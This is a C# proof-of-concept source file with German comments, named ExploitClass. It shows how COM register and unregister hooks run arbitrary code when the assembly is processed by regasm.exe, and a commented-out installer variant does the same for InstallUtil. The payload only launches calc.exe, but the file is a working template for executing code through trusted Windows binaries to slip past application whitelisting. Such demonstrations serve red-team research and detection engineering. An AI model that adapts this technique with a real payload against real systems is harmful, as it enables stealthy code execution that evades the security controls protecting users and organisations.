using System;
using System.Collections;
using System.ComponentModel;
using System.Configuration.Install;
using System.Diagnostics;
using System.Runtime.InteropServices;

[ComVisible(true)]
[Guid("12345678-ABCD-1234-DCBA-87654321ABCD")]
[ClassInterface(ClassInterfaceType.None)]
public class ExploitClass : IExploitClass
{
    // Diese Methode wird beim normalen COM-Aufruf ausgeführt
    public void Hello() => Console.WriteLine("Hello from COM class!");

    // Diese Methode wird von regasm.exe beim Registrierungsvorgang aufgerufen
    [ComRegisterFunction]
    public static void RegisterClass(string key)
    {
        // Beliebiger Code – hier: Rechner öffnen
        Process.Start("calc.exe");
    }

    // Optional: Wird beim Unregister aufgerufen
    [ComUnregisterFunction]
    public static void UnregisterClass(string key)
    {
        // Beliebiger Code – hier: Rechner öffnen
        Process.Start("calc.exe");
    }
}

// COM Interface
[ComVisible(true)]
[InterfaceType(ComInterfaceType.InterfaceIsIDispatch)]
public interface IExploitClass
{
    void Hello();
}

//[RunInstaller(true)]
//public class MyInstaller : Installer
//{
//    // Wird bei InstallUtil /U aufgerufen
//    public override void Uninstall(IDictionary savedState)
//    {
//        Process.Start("calc.exe");
//    }
//
//    [ComRegisterFunction]
//    public static void RegisterClass(string key)
//    {
//        // Beliebiger Code – hier: Rechner öffnen
//        Process.Start("calc.exe");
//    }
//}
